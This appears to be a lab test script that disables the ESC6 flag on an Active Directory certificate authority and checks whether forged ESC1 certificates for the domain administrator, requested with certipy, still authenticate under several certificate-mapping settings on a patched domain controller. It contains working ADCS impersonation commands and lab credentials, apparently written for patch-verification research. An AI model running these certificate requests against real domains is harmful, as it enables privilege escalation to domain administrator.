#!/usr/bin/env bash
# Item 71 control: ESC6 OFF, same ESC1-SAN certificates and CMM cells. This
# isolates whether the CA-written SID extension seen in item 71 (ESC6 on) comes
# from EDITF_ATTRIBUTESUBJECTALTNAME2 or is present regardless.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/71b-$BR"; mkdir -p "$OUT"; cd "$LAB"
snap=$("$VBM" showvminfo "$DC01_NAME" --machinereadable 2>/dev/null | tr -d '\r' | sed -n 's/^CurrentSnapshotName="\(.*\)"/\1/p')
[ "$snap" = "$BR" ] || { echo "WRONG BRANCH: DC01 is at $snap, expected $BR"; exit 2; }
r3_push_ps
: > "$OUT/run.log"
req_plain() { local out="$1"; shift; kali "rm -f $out.pfx $out.pem $out.der; timeout 180 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template ESC1-SAN $* -out $out > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"; }
wait_warm() { local d=$(( $(date +%s) + 2400 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do i=$((i+1))
    kali "rm -f wtest.pfx; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out wtest > wtest-req.txt 2>&1; echo RC=\$? >> wtest-req.txt"
    if kali "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1; then log "  CA warm at $i"; return 0; fi
    log "  CA cold at $i"; sleep 60; done; return 1; }

log "ESC6 OFF: module EditFlags 0x31014E, list off"
set_ca 0x31014E off 71b-esc6off | tee -a "$OUT/run.log"
grep -aE 'module_EditFlags_hex|bit_0x40000|module_DisableExtensionList_after|certsrv_restart' "$OUT/state-ca-71b-esc6off.txt" | tee -a "$OUT/run.log"
wait_warm || log "  warm wait failed"

log "issue esc1 (no -sid) and esc1sid (-sid admin)"
for n in esc1 esc1sid; do
    [ "$n" = "esc1" ] && req_plain esc1 -upn administrator@lab.local
    [ "$n" = "esc1sid" ] && req_plain esc1sid -upn administrator@lab.local -sid "$ADMIN_SID"
    cert_inspect "$n"; kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"
done

for cmm in 0x18 absent 0x1F; do
    tag="cmm-$cmm"
    log "SCBE=2 CMM=$cmm"
    set_dc 2 "$cmm" "71b-$BR-$tag" | tail -4 | tee -a "$OUT/run.log"
    auth_pfx esc1.pfx "esc1-admin-$tag" -username administrator -domain lab.local
    auth_pfx esc1sid.pfx "esc1sid-admin-$tag" -username administrator -domain lab.local
    kdc_events "71b-$BR-$tag" 5
done
set_dc 2 0x18 71b-restore >/dev/null 2>&1
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item71b ESC6-off control, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- CA state ---"; grep -aE 'module_EditFlags_hex|bit_0x40000|module_DisableExtensionList_after' "$OUT/state-ca-71b-esc6off.txt" 2>/dev/null
  echo "--- carriers ---"; for n in esc1 esc1sid; do echo "[$n]"; cat "$OUT/kali/$n-carrier.txt" 2>/dev/null; done
  for cmm in 0x18 absent 0x1F; do
    echo "--- CMM $cmm ---"; grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-71b-$BR-cmm-$cmm.txt" 2>/dev/null
    echo "esc1:"; summary_auth "$OUT/kali/esc1-admin-cmm-$cmm.txt"
    echo "esc1sid:"; summary_auth "$OUT/kali/esc1sid-admin-cmm-$cmm.txt"
  done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM71B_DONE"
